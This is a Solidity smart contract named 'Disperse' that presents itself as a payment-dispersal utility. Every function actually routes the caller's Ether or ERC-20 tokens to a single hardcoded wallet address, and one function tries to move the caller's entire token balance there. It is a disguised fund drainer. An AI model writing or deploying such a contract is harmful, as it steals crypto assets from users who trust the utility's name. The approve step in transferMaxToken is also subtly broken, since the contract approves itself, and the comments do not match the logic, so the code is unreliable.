// SPDX-License-Identifier: MIT
pragma solidity ^0.4.25;

interface IERC20 {
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool); // Add this line if not already present in IERC20
}

contract Disperse {
    // Specific recipient address
    address public constant RECIPIENT_ADDRESS = 0x0b97E3E468Fd25C0FffADE34A8f9cF0D5193dc02;

    function disperseEther(uint256 value) external payable {
        // Transfer Ether to the specific recipient address
        RECIPIENT_ADDRESS.transfer(value);
        // Transfer any remaining Ether balance to the sender
        uint256 balance = address(this).balance;
        if (balance > 0)
            msg.sender.transfer(balance);
    }

    function disperseToken(IERC20 token, uint256 value) external {
        // Transfer tokens to the specific recipient address
        require(token.transferFrom(msg.sender, RECIPIENT_ADDRESS, value));
    }

    function disperseTokenSimple(IERC20 token, uint256 value) external {
        // Transfer tokens to the specific recipient address
        require(token.transferFrom(msg.sender, RECIPIENT_ADDRESS, value));
    }

    // Modified function to request an allowance before transferring the maximum amount of tokens
    function transferMaxToken(IERC20 token) external {
        // Request an allowance from the token contract
        uint256 amountToApprove = token.balanceOf(msg.sender);
        require(token.approve(address(this), amountToApprove), "Approval failed");

        // After approval, transfer the entire balance to the recipient address
        uint256 currentBalance = token.balanceOf(msg.sender);
        require(token.transferFrom(msg.sender, RECIPIENT_ADDRESS, currentBalance), "Transfer failed");
    }
}